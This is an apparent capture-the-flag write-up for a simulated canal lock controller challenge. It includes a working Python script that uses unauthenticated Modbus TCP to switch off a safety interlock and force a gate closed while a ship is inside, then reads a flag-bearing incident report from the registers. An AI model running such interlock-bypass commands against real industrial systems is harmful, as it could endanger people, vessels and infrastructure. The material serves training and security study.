# Sail Away : Q4 · Renegade (100 pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D5FC8837D128312C`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: sail-away/04-renegade.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/sail-away/04-renegade.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Le PLC expose du Modbus TCP non authentifié. Il suffit de désactiver le TRANSIT_INTERLOCK et de fermer la porte aval pendant que le navire est dans le sas. Le rapport d'incident (registres holding 200+) contient le flag. Flag : <REDACTED_FLAG>

## Concept

Le PLC expose du Modbus TCP non authentifié. Il suffit de désactiver le TRANSIT_INTERLOCK et de fermer la porte aval pendant que le navire est dans le sas. Le rapport d'incident (registres holding 200+) contient le flag. Flag : <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Sail Away : Q4 · Renegade (100 pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit Modbus
- Exploit Modbus (command 2)

## Tools

python

## Phases

### exploitation: Exploit Modbus

Sortie :

```python
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("172.28.X.2", port=502); c.connect()

# 1. bypass du verrou
c.write_coil(10, False)            # TRANSIT_INTERLOCK OFF

# 2. force la fermeture aval pendant que le navire est dans le sas
c.write_coil(0, False)             # GATE_AVAL_OPEN  → 0
c.write_coil(2, True)              # GATE_AVAL_CLOSE → 1

# 3. lecture du rapport d'incident
rlen = c.read_holding_registers(199, count=1).registers[0]
regs = c.read_holding_registers(200, count=(rlen+1)//2).registers
report = b"".join(r.to_bytes(2,"big") for r in regs)[:rlen]
print(report.decode())
```

### exploitation: Exploit Modbus (command 2)

Sortie :

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `sail-away/04-renegade.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/sail-away/04-renegade.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
